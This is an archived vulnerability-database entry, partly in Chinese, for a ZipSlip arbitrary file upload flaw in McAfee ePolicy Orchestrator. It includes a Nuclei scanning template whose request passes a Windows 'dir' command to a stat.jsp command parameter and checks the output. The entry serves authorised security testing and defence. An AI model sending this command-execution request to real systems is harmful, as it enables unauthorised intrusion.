---
title: 'mcafee-epo-rce: McAfee ePolicy Orchestrator - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: mcafee
product: McAfee ePolicy Orchestrator
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mcafee-epo-rce.yaml
biupoc_url: https://poc.biu.life/ti/BV3tTHFLLvRttONlrgoSBG_uzFX56cR1hReF_lCOjtDp-EHonNmT7tM3sNU0NuTqfMgPQoMe4Gl931FjfrMPD5ot4GmvyLMEyd3wIEnS8tISG6J_Wc9JiQ
references:
- https://s4e.io/tools/mcafee-epolicy-orchestrator-arbitrary-file-upload
- https://swarm.ptsecurity.com/vulnerabilities-in-mcafee-epolicy-orchestrator/
- https://github.com/advisories/GHSA-xw72-87hw-9gf3
- https://www.kb.cert.org/vuls/id/209131
- https://www.tenable.com/plugins/nessus/110813
- https://github.com/sobinge/nuclei-templates/blob/main/http/vulnerabilities/other/mcafee-epo-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/mcafee-epolicy-orchestrator-rce.html
- https://nvd.nist.gov/vuln/detail/CVE-2013-0141
---

# mcafee-epo-rce: McAfee ePolicy Orchestrator - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BV3tTHFLLvRttONlrgoSBG_uzFX56cR1hReF_lCOjtDp-EHonNmT7tM3sNU0NuTqfMgPQoMe4Gl931FjfrMPD5ot4GmvyLMEyd3wIEnS8tISG6J_Wc9JiQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：McAfee ePolicy Orchestrator
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

McAfee ePolicy Orchestrator (ePO) is vulnerable to a ZipSlip vulnerability which allows arbitrary file upload when archives are unpacked if the names of the packed files are not properly sanitized. An attacker can create archives with files containing "../" in their names, making it possible to upload arbitrary files to arbitrary directories or overwrite existing ones during archive extraction.

## PoC

```yaml
id: mcafee-epo-rce

info:
  name: McAfee ePolicy Orchestrator - Arbitrary File Upload
  author: dwisiswant0
  severity: high
  description: |
    McAfee ePolicy Orchestrator (ePO) is vulnerable to a ZipSlip vulnerability which allows arbitrary file upload when archives are unpacked if the names of the packed files are not properly sanitized. An attacker can create archives with files containing "../" in their names, making it possible to upload arbitrary files to arbitrary directories or overwrite existing ones during archive extraction.
  reference:
    - https://swarm.ptsecurity.com/vulnerabilities-in-mcafee-epolicy-orchestrator/
  metadata:
    max-request: 1
  tags: mcafee,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/stat.jsp?cmd=chcp+437+%7c+dir"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "text/html"
        part: header

      - type: regex
        regex:
          - "Volume (in drive [A-Z]|Serial Number) is"
        part: body
# digest: 4b0a00483046022100ad64b0c444d65a9871a9a73452e78d3af66468e81b6f97d3374ebaa188009b870221009c05008d0b153a286754db85639e1cfc71f03531d323c927da6810a0e26afb59:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mcafee-epo-rce-mcafee-epolicy-orchestrator-arbitrary-file-upload.yaml`](../../pocs/2025/2025_mcafee-epo-rce-mcafee-epolicy-orchestrator-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mcafee-epo-rce.yaml
- https://s4e.io/tools/mcafee-epolicy-orchestrator-arbitrary-file-upload
- https://swarm.ptsecurity.com/vulnerabilities-in-mcafee-epolicy-orchestrator/
- https://github.com/advisories/GHSA-xw72-87hw-9gf3
- https://www.kb.cert.org/vuls/id/209131
- https://www.tenable.com/plugins/nessus/110813
- https://github.com/sobinge/nuclei-templates/blob/main/http/vulnerabilities/other/mcafee-epo-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/mcafee-epolicy-orchestrator-rce.html
- https://nvd.nist.gov/vuln/detail/CVE-2013-0141
